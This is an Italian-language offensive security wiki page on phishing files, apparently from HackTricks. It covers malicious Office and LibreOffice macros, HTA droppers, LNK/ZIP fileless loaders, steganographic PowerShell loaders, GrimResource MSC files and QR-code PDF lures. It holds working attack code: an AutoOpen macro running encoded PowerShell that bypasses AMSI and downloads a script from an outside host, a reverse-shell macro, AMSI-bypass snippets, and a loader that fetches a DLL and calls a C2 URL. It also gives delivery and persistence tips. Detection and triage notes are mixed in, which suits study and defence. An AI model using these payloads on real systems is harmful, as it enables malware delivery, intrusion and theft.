# <span class="translation-source-anchor" id="phishing-files--documents"></span>File e documenti di phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Documenti Office

Microsoft Word esegue la convalida dei dati del file prima di aprirlo. La convalida dei dati viene eseguita identificando la struttura dei dati in base allo standard OfficeOpenXML. Se durante l'identificazione della struttura dei dati si verifica un errore, il file analizzato non verrà aperto.

Di solito, i file Word che contengono macro usano l'estensione `.docm`. Tuttavia, è possibile rinominare il file modificandone l'estensione e mantenere comunque la capacità di eseguire macro.\
Ad esempio, per progettazione un file RTF non supporta le macro, ma un file DOCM rinominato RTF verrà gestito da Microsoft Word e potrà eseguire macro.\
Gli stessi meccanismi e componenti interni si applicano a tutti i programmi della suite Microsoft Office (Excel, PowerPoint ecc.).

Puoi usare il comando seguente per verificare quali estensioni verranno eseguite da alcuni programmi Office:

```bash
assoc | findstr /i "word excel powerp"
```

Anche i file DOCX che fanno riferimento a un modello remoto (File –Opzioni –Componenti aggiuntivi –Gestisci: Modelli –Vai) contenente macro possono «eseguire» macro.

### <span class="translation-source-anchor" id="external-image-load"></span>Caricamento di immagini esterne

Vai a: _Inserisci --> Parti rapide --> Campo_\
_**Categorie**: Collegamenti e riferimenti, **Nomi dei campi**: includePicture e **Nome file o URL**:_ http://<ip>/whatever

![Documenti Office - Caricamento di immagini esterne: vai a: Inserisci -- Parti rapide -- Campo](<../../images/image (155).png>)

Per analizzare un documento ricevuto, anziché crearne uno, consulta [Analisi delle macro VBA: codice spazzatura e UserForm](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Backdoor tramite macro

È possibile usare le macro per eseguire codice arbitrario dal documento.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Funzioni di caricamento automatico

Più sono comuni, più è probabile che l'antivirus le rilevi.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Esempi di codice per macro

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` con frammenti del payload nelle celle

Una macro `.xlsm` può conservare un eseguibile codificato nelle celle del foglio di lavoro anziché nel codice sorgente VBA. Nell'esempio riportato, `Workbook_Open` chiama una routine che concatena i dati Base64 a partire da `Sheets("Sheet 1").Range("D11")` e proseguendo verso il basso fino a una cella vuota, li decodifica, li scrive in `%ProgramData%` e li avvia. La macro deve essere abilitata o autorizzata a essere eseguita automaticamente; l'estratto mostra solo la ricostruzione dei dati dalle celle, non le routine helper per la decodifica e la scrittura dei file.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

La routine riportata scrive e avvia il file solo quando `Dir(payload) = ""`. Se il percorso esiste già, alle aperture successive salta entrambe le operazioni.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Rimuovere manualmente i metadati

Vai a **File > Info > Ispeziona documento > Ispeziona documento** per aprire lo strumento di controllo del documento. Fai clic su **Controlla** e poi su **Rimuovi tutto** accanto a **Proprietà del documento e informazioni personali**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Estensione DOC

Al termine, seleziona il menu a discesa **Salva come** e cambia il formato da **`.docx`** a **Word 97-2003 `.doc`**.\
Fallo perché **non puoi salvare le macro all'interno di un `.docx`** e c'è uno **stigma** **associato** all'estensione **`.docm`** abilitata per le macro (ad es. l'icona della miniatura ha un enorme `!` e alcuni gateway web/e-mail le bloccano del tutto). Pertanto, questa **vecchia estensione `.doc` è il miglior compromesso**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Generatori di macro dannose

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Generatore di macro Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Macro di esecuzione automatica di LibreOffice ODT (Basic)

I documenti LibreOffice Writer possono incorporare macro Basic ed eseguirle automaticamente all'apertura del file associando la macro all'evento **Apri documento** (Strumenti → Personalizza → Eventi → Apri documento → Macro…).<sup>[[1]](#references)</sup> Una semplice macro reverse shell è simile a questa:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Nota le virgolette raddoppiate (`""`) all'interno della stringa: LibreOffice Basic le usa per rappresentare le virgolette letterali, quindi i payload che terminano con `...==""")` mantengono bilanciati sia il comando interno sia l'argomento Shell.

Suggerimenti per la distribuzione:

- Salva come `.odt` e associa la macro all'evento del documento, in modo che venga eseguita immediatamente all'apertura.
- Quando invii e-mail con `swaks`, usa `--attach @resume.odt` (`@` è necessario affinché vengano inviati i byte del file e non la stringa del nome file come allegato). Questo è fondamentale quando si abusano server SMTP che accettano destinatari `RCPT TO` arbitrari senza convalida.

## <span class="translation-source-anchor" id="hta-files"></span>File HTA

Un HTA è un programma Windows che **combina HTML e linguaggi di scripting (come VBScript e JScript)**. Genera l'interfaccia utente e viene eseguito come applicazione «completamente attendibile», senza i vincoli del modello di sicurezza di un browser.

Un HTA viene eseguito usando **`mshta.exe`**, che in genere viene **installato** insieme a **Internet Explorer**, rendendo **`mshta` dipendente da IE**. Quindi, se è stato disinstallato, gli HTA non potranno essere eseguiti.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Finte schede di allegati nelle e-mail HTML

Un'e-mail HTML può imitare la scheda di anteprima degli allegati nativa di un provider, anziché includere un vero allegato. Talos ha osservato una scheda Gmail ricostruita a partire da quattro parti MIME PNG in linea codificate in Base64. L'intero controllo visivo era racchiuso in un unico anchor e un valore del destinatario in `?m=<target-id>` consentiva il tracciamento per destinatario. Il link iniziava con `//` anziché con `http://` o `https://`; i browser risolvono questa forma relativa al protocollo, ma gli estrattori di URL che riconoscono solo URL completi possono non rilevarla.<sup>[[11]](#references)</sup>

Durante l'analisi, esamina il MIME grezzo anziché fidarti dell'elenco degli allegati visualizzato. Ricostruisci come le parti immagine in linea compongono la scheda visiva, individua l'anchor che la racchiude e normalizza i valori `href` relativi al protocollo prima di estrarre gli URL.<sup>[[11]](#references)</sup>

Per informazioni sullo spoofing del mittente dell'envelope/header e sui test di allineamento DMARC, consulta [Contromisure allo spoofing della posta SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Forzare l’autenticazione NTLM

Esistono diversi modi per **forzare l’autenticazione NTLM «da remoto»**; per esempio, si possono aggiungere **immagini invisibili** alle email o a pagine HTML a cui l’utente accederà (anche tramite HTTP MitM?). Oppure inviare alla vittima l’**indirizzo di file** che **innescheranno** un’**autenticazione** semplicemente **aprendo la cartella.**

**Consulta queste idee e altre ancora nelle pagine seguenti:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relay NTLM

Ricorda che non puoi solo rubare l’hash o l’autenticazione, ma anche **eseguire attacchi NTLM relay**:

- [**Attacchi NTLM Relay**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (NTLM relay verso i certificati)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>LNK a `ftp.exe` per predisporre comandi locali

Un collegamento può avviare `ftp.exe -s:icon.ico` con un file di comandi testuali camuffato tramite un’estensione immagine.<sup>[[12]](#references)</sup> L’opzione `-s:` legge i comandi FTP locali; in Windows 8 e versioni successive, il file deve essere codificato in UTF-8.<sup>[[13]](#references)</sup> Una riga che inizia con `!` esegue un comando locale tramite `cmd /c`, senza inviarlo a un server FTP. Per questo percorso di esecuzione locale non è necessaria una connessione FTP.<sup>[[14]](#references)</sup> Nella catena descritta, lo script FTP rimandava a un secondo file di comandi. È importante usare la riga completa con `!`: `!more res.ico` da solo visualizza il file, mentre una pipe verso `cmd` ne esegue il contenuto.<sup>[[12]](#references)[[14]](#references)</sup>

La stessa catena usava un’attività ricorrente per rileggere un file di comandi scrivibile, invece di installare un nuovo eseguibile a ogni aggiornamento. L’azione dell’attività era `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; il file conteneva un comando che recuperava le istruzioni al momento dell’esecuzione. Una variante correlata scaricava un file di comandi sostitutivo prima dell’esecuzione pianificata. Il file deve essere presente e leggibile quando si attiva l’attività; `conhost` non eleva i privilegi dell’attività oltre il token utente configurato.<sup>[[12]](#references)</sup> Consulta [esecuzione tramite attività pianificata](../../windows-hardening/lateral-movement/atexec.md) per i dettagli sul funzionamento delle attività.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Collegamento VHDX con MSI nascosto e documento-esca

Un VHDX montato può mostrare un LNK visibile e nascondere un MSI e un foglio di calcolo-esca nello stesso volume. Nella catena descritta, il LNK usava `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Il separatore `&` apre il documento-esca anche se il comando dell’installer non riesce; l’apertura del documento non dimostra che l’installazione sia riuscita. Si tratta di una variante di distribuzione dell’[esecuzione tramite azione personalizzata MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), non di un’escalation dei privilegi tramite MSI di per sé.<sup>[[12]](#references)</sup>

Per questo MSI, `CustomAction.Type` **194** combina un EXE memorizzato nella tabella `Binary` (**2**) con i flag ignora-codice-di-ritorno (**64**) e asincrono (**128**). La combinazione **64 + 128** fa sì che Windows Installer non attenda il completamento dell’EXE; il solo flag 128 farebbe attendere la fine della sequenza.<sup>[[15]](#references)[[16]](#references)</sup> Prima di attribuire l’esecuzione a quell’EXE incorporato, controlla il `Source` dell’azione rispetto alla tabella `Binary` e la sua posizione in `InstallExecuteSequence`. a quell’EXE incorporato.<sup>[[12]](#references)[[15]](#references)</sup> Un [percorso UNC WebDAV può distribuire un MSI remoto](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), ma si tratta di un punto di ingresso diverso.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Loader LNK + payload incorporati in ZIP (catena fileless)

Campagne particolarmente efficaci distribuiscono un archivio ZIP contenente due documenti-esca legittimi (PDF/DOCX) e un file .lnk malevolo. Il trucco è che il loader PowerShell effettivo è archiviato nei byte grezzi dello ZIP, dopo un marcatore univoco, e il file .lnk lo estrae e lo esegue interamente in memoria.<sup>[[2]](#references)</sup>

Flusso tipico implementato dal one-liner PowerShell nel file .lnk:

1) Individua lo ZIP originale nei percorsi comuni: Desktop, Downloads, Documents, %TEMP%, %ProgramData% e nella cartella superiore rispetto alla directory di lavoro corrente.
2) Legge i byte dello ZIP e cerca un marcatore hardcoded (ad es. xFIQCV). Tutto ciò che segue il marcatore è il payload PowerShell incorporato.
3) Copia lo ZIP in %ProgramData%, lo estrae lì e apre il documento-esca .docx per sembrare legittimo.
4) Ignora AMSI per il processo corrente: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Deoffusca la fase successiva (ad es. rimuovendo tutti i caratteri #) e la esegue in memoria.

Struttura PowerShell di esempio per estrarre ed eseguire la fase incorporata:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Note
- La distribuzione spesso abusa dei sottodomini PaaS di provider affidabili (ad es., *.herokuapp.com) e può applicare filtri ai payload (fornendo ZIP innocui in base a IP/UA).
- La fase successiva spesso decifra shellcode codificato in base64/XOR e lo esegue tramite Reflection.Emit + VirtualAlloc per ridurre al minimo gli artefatti su disco.

Persistenza utilizzata nella stessa catena
- Hijacking della COM TypeLib del controllo Microsoft Web Browser, affinché IE/Explorer o qualsiasi app che lo incorpora rilanci automaticamente il payload.<sup>[[2]](#references)[[4]](#references)</sup> Vedi qui i dettagli e i comandi già pronti all'uso:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- File ZIP contenenti la stringa ASCII del marcatore (ad es. xFIQCV) aggiunta ai dati dell'archivio.
- File .lnk che scorre le cartelle dell'utente e quelle superiori per individuare lo ZIP e aprire un documento-esca.
- Manomissione di AMSI tramite `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Conversazioni aziendali di lunga durata che terminano con link ospitati su domini PaaS affidabili.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>File LNK con esca in primo piano → persistenza tramite attività pianificata → caricamento laterale di un CPL affidabile

Un altro schema ricorrente è un **file `.lnk` che si spaccia per un documento** e apre subito un'esca innocua, mentre prepara in background la catena effettiva.<sup>[[3]](#references)</sup>

Flusso osservato:
1. Il collegamento **si camuffa da PDF** e usa `conhost.exe` o un proxy simile per avviare un downloader PowerShell offuscato.
2. PowerShell frammenta i token più ovvi (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), così i rilevamenti più semplici che cercano `iwr`, `gci`, `ren`, `cpi` o `schtasks` non individuano il comando.
3. Lo stager scarica prima il **documento-esca**, lo apre per la vittima e poi ricostruisce in background i file malevoli.
4. I payload possono essere scritti con **estensioni fuorvianti** e poi rinominati rimuovendo caratteri riempitivi, ritardando la comparsa di artefatti `.exe` / `.cpl` evidenti.
5. La persistenza viene stabilita con un **attività pianificata a intervalli di un minuto** che avvia un binario host attendibile da un percorso scrivibile dall'utente.

Indizi minimi per individuare questo schema:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Una struttura di staging utile da riconoscere è:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` o `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Perché il secondo stadio è furtivo

Nel caso di studio di Rapid7, l'attività pianificata avviava ripetutamente **`Fondue.exe`** da `C:\Users\Public\`. Poiché **`APPWIZ.cpl`** era stato posizionato accanto e esportava **`RunFODW`**, il binario Microsoft attendibile caricava lateralmente il CPL dell'attaccante invece della copia legittima di sistema.

Il CPL quindi:
- Legge un blob **AES-256-CBC** da `C:\Windows\Tasks\editor.dat`
- Lo decritta tramite **Windows CNG / `bcrypt.dll`**
- Alloca memoria eseguibile e vi copia lo shellcode decrittato
- Lo esegue indirettamente passando il puntatore allo shellcode come callback di **`EnumUILanguagesW`**

Vale la pena cercare separatamente quest'ultimo passaggio: spesso il malware evita un salto diretto `((void(*)())buf)()` e sfrutta invece una **WinAPI legittima che accetta una callback** per trasferire l'esecuzione.

Il payload decrittato in questa campagna era shellcode **Donut** , che ha quindi mappato interamente in memoria il PE finale e corretto **AMSI/WLDP/ETW** nel processo corrente prima di cedere l'esecuzione. Per approfondire il caricamento laterale e le fasi successive eseguite in memoria, consulta:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Punti di analisi pratici:
- Un `.lnk` che avvia `powershell.exe` o `conhost.exe`, seguito da un documento esca visibile.
- Download di breve durata in **`C:\Users\Public\`** , seguiti dalla rinomina immediata da estensioni senza senso.
- Attività pianificate con nomi anonimi, come `GoogleErrorReport`, eseguite da **directory scrivibili dall'utente**.
- Binari attendibili che caricano file **`.cpl` / `.dll`** dalla stessa directory non di sistema.
- Blob di testo Base64 scritti in **`C:\Windows\Tasks\`** e poi letti dal modulo caricato lateralmente.

Per caricare direttamente applet remote invece di eseguire il sideload di CPL locali, consulta [Applet del Pannello di controllo tramite WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Payload delimitati tramite steganografia nelle immagini (stager PowerShell)

Le recenti catene di caricamento distribuiscono JavaScript/VBS offuscato che decodifica ed esegue uno stager PowerShell Base64. Lo stager scarica un'immagine (spesso GIF) contenente una DLL .NET codificata in Base64 e nascosta come testo semplice tra marcatori univoci di inizio e fine. Lo script cerca questi delimitatori (esempi riscontrati in natura: «<<sudo_png>> … <<sudo_odt>>>»), estrae il testo compreso tra essi, lo decodifica da Base64 in byte, carica l’assembly in memoria e invoca un metodo di ingresso noto con l’URL C2.<sup>[[5]](#references)</sup>

Flusso di lavoro
- Fase 1: dropper JS/VBS archiviato → decodifica il Base64 incorporato → avvia uno stager PowerShell con -nop -w hidden -ep bypass.
- Fase 2: lo stager PowerShell → scarica un’immagine, estrae il Base64 delimitato da marcatori, carica la DLL .NET in memoria e ne chiama il metodo (ad es., VAI) passando l’URL C2 e le opzioni.
- Fase 3: il loader recupera il payload finale e in genere lo inietta tramite process hollowing in un binario attendibile (comunemente MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Scopri qui di più sul process hollowing e sull’esecuzione proxy tramite utilità attendibili:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Esempio PowerShell per estrarre una DLL da un’immagine e invocare un metodo .NET in memoria:

<details>
<summary>Estrattore e loader di payload steganografici PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Note
- Si tratta di ATT&CK T1027.003 (steganografia/nascondimento tramite marcatori).<sup>[[6]](#references)</sup> I marcatori variano da una campagna all’altra.
- Prima di caricare l’assembly vengono comunemente applicati l’elusione di AMSI/ETW e la deoffuscazione delle stringhe.
- Ricerca delle minacce: analizzare le immagini scaricate alla ricerca di delimitatori noti; individuare PowerShell che accede alle immagini e decodifica immediatamente blocchi Base64.

Vedi anche gli strumenti steganografici e le tecniche di estrazione:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Dropper JS/VBS → staging PowerShell tramite Base64

Una fase iniziale ricorrente consiste in un piccolo file `.js` o `.vbs` fortemente offuscato, distribuito all’interno di un archivio. Il suo unico scopo è decodificare una stringa Base64 incorporata e avviare PowerShell con `-nop -w hidden -ep bypass` per predisporre la fase successiva tramite HTTPS.<sup>[[5]](#references)</sup>

Logica schematica (astratta):
- Leggere il contenuto del proprio file
- Individuare un blocco Base64 tra stringhe spazzatura
- Decodificarlo in codice PowerShell ASCII
- Eseguirlo con `wscript.exe`/`cscript.exe` che avviano `powershell.exe`

Indicatori utili per la ricerca
- Allegati JS/VBS archiviati che avviano `powershell.exe` con `-enc`/`FromBase64String` nella riga di comando.
- `wscript.exe` che avvia `powershell.exe -nop -w hidden` da percorsi temporanei dell’utente.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Documenti MSC come contenitori di esecuzione (GrimResource)

I file di Microsoft Management Console (`.msc`) sono definizioni XML della console, normalmente aperte da `mmc.exe`. **GrimResource** sfrutta un riferimento `StringTable` a una risorsa `apds.dll` che contiene una vecchia vulnerabilità XSS, così che l’apertura della console appositamente creata da parte di un utente esegua JavaScript all’interno di `mmc.exe`. I campioni osservati combinavano offuscamento basato su `transformNode` e **DotNetToJScript** per istanziare un payload .NET senza ricorrere al consueto vettore delle macro di Office.<sup>[[9]](#references)</sup>

Per il triage statico, tratta un file MSC non attendibile come testo e **non** fare doppio clic:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Tra gli indicatori di runtime più significativi vi sono `mmc.exe` che carica CLR o componenti di script, crea connessioni di rete oppure avvia `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` o un eseguibile inatteso. Il formato è legittimo, quindi i rilevamenti dovrebbero correlare **origine + contenuti XML/script sospetti + comportamento di `mmc.exe`** , anziché bloccare tutti i file MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>Reindirizzamenti tramite PDF/QR e distribuzione condizionata dei payload

Un PDF non ha bisogno di un exploit per essere utile. Le campagne recenti inseriscono un **codice QR o un normale link** in un documento dall'aspetto innocuo, spostano la sessione del browser al di fuori dei controlli della posta elettronica e personalizzano la destinazione con l'indirizzo del destinatario. Microsoft ha documentato PDF del 2025 con URL dei codici QR univoci per ciascun destinatario, che conducevano all'infrastruttura di raccolta delle credenziali RaccoonO365; una catena parallela usava filtri basati su IP e ambiente per fornire un percorso JavaScript/MSI ai visitatori selezionati, ma un PDF innocuo agli scanner o ai client non autorizzati.<sup>[[10]](#references)</sup>

Esamina sia le azioni del PDF sia i codici QR visualizzati. Un QR può essere disegnato in formato vettoriale anziché salvato come immagine estraibile, quindi rasterizza ogni pagina oltre a estrarre le immagini incorporate:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Esamina le destinazioni decodificate e i reindirizzamenti da un sistema di analisi isolato, senza autenticarti. Tra le caratteristiche utili per la ricerca figurano PDF contenenti solo un QR con messaggi email quasi vuoti, l'indirizzo email del destinatario incorporato in un parametro di query, vari reindirizzamenti tramite servizi di hosting affidabili e contenuti diversi in base a IP, geolocalizzazione, cookie, referrer o user agent. Confronta le richieste usando profili controllati, perché una singola richiesta da una sandbox potrebbe ricevere solo l'esca.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>File Windows usati per sottrarre hash NTLM

Consulta la pagina sui **luoghi in cui sottrarre credenziali NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HTB Job – Macro di LibreOffice → webshell IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – Campagna ZipLine: un sofisticato attacco di phishing che prende di mira aziende statunitensi](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: tracciamento delle tecniche di Dropping Elephant attraverso una catena di loader a tema cinese](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Dirottare TypeLib – Nuova tecnica di persistenza COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – Il loader PhantomVAI distribuisce diversi infostealer](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Steganografia (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Svuotamento del processo (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Esecuzione tramite proxy di utilità per sviluppatori attendibili: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Microsoft Management Console per l'accesso iniziale e l'elusione dei controlli](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blog sulla sicurezza Microsoft – Gli attori delle minacce sfruttano il periodo delle dichiarazioni dei redditi per distribuire campagne di phishing a tema fiscale](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – catena di distribuzione UAT-11587 e backdoor Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER amplia il proprio arsenale con PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - comando ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
